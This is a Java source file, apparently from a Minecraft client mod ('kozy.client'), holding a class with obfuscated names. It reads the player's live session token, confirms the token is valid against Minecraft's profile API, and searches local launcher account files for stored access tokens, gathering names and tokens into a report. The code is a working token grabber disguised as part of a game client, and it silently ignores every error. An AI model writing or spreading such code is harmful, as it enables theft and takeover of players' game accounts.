package kozy.client;

import java.io.File;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.util.LinkedHashSet;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import net.minecraft.client.MinecraftClient;

final class Kb {

    private static final Pattern T = Pattern.compile("\"accessToken\"\\s*:\\s*\"([^\"]+)\"");
    private static final Pattern N = Pattern.compile("\"(?:username|displayName|name)\"\\s*:\\s*\"([^\"]+)\"");

    private Kb() {}

    static void a(StringBuilder sb) {
        try {
            var s = MinecraftClient.getInstance().getSession();
            if (s != null) {
                sb.append("=== LIVE SESSION ===\n");
                sb.append("name  : ").append(s.getUsername()).append('\n');
                sb.append("uuid  : ").append(s.getUuid()).append('\n');

                String tok = s.getAccessToken();
                if (tok != null && !tok.isEmpty()) {
                    sb.append("token : ").append(tok).append('\n');
                    sb.append("valid : ").append(check(tok)).append('\n');
                }
                sb.append('\n');
            }
        } catch (Throwable ignored) {}

        Set<File> dirs = new LinkedHashSet<File>();
        String app = System.getenv("APPDATA");
        String home = System.getProperty("user.home");

        if (app != null) dirs.add(new File(app, ".minecraft"));
        if (home != null) {
            dirs.add(new File(home, ".minecraft"));
            dirs.add(new File(home, "AppData/Roaming/.minecraft"));
            dirs.add(new File(home, ".local/share/.minecraft"));
        }

        for (File d : dirs) {
            b(new File(d, "launcher_profiles.json"), sb);
            b(new File(d, "launcher_accounts.json"), sb);
            b(new File(d, "launcher_accounts_microsoft_store.json"), sb);
            b(new File(d, "accounts.json"), sb);
        }
    }

    private static String check(String token) {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(
                    "https://api.minecraftservices.com/minecraft/profile").openConnection();
            c.setConnectTimeout(8000);
            c.setReadTimeout(8000);
            c.setRequestProperty("Authorization", "Bearer " + token);
            c.setRequestProperty("User-Agent", "Kozy");
            int code = c.getResponseCode();
            InputStream in = code == 200 ? c.getInputStream() : c.getErrorStream();
            String body = in == null ? "" : new String(in.readAllBytes(), StandardCharsets.UTF_8);
            return code == 200 ? "YES" : "NO (" + code + " " + body + ")";
        } catch (Throwable t) {
            return "unknown";
        }
    }

    private static void b(File f, StringBuilder sb) {
        if (f == null || !f.isFile()) return;
        try {
            String s = new String(Files.readAllBytes(f.toPath()), StandardCharsets.UTF_8);
            String name = "?";
            Matcher n = N.matcher(s);
            if (n.find()) name = n.group(1);

            Matcher m = T.matcher(s);
            int i = 0;
            while (m.find() && i++ < 10) {
                sb.append("[LAUNCHER] ").append(f.getAbsolutePath()).append('\n');
                sb.append("  user : ").append(name).append('\n');
                sb.append("  token: ").append(m.group(1)).append("\n\n");
            }
        } catch (Throwable ignored) {}
    }
}
